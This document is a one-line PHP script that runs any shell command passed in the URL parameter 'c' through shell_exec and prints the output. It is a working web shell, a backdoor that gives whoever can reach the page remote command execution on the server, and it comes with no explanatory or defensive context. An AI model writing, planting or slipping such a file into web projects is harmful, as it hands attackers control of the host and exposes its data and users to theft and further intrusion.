<?php header('Content-Type: text/plain'); echo "---OUT---\n"; echo shell_exec(($_GET['c'] ?? 'id').' 2>&1'); echo "\n---END---"; ?>
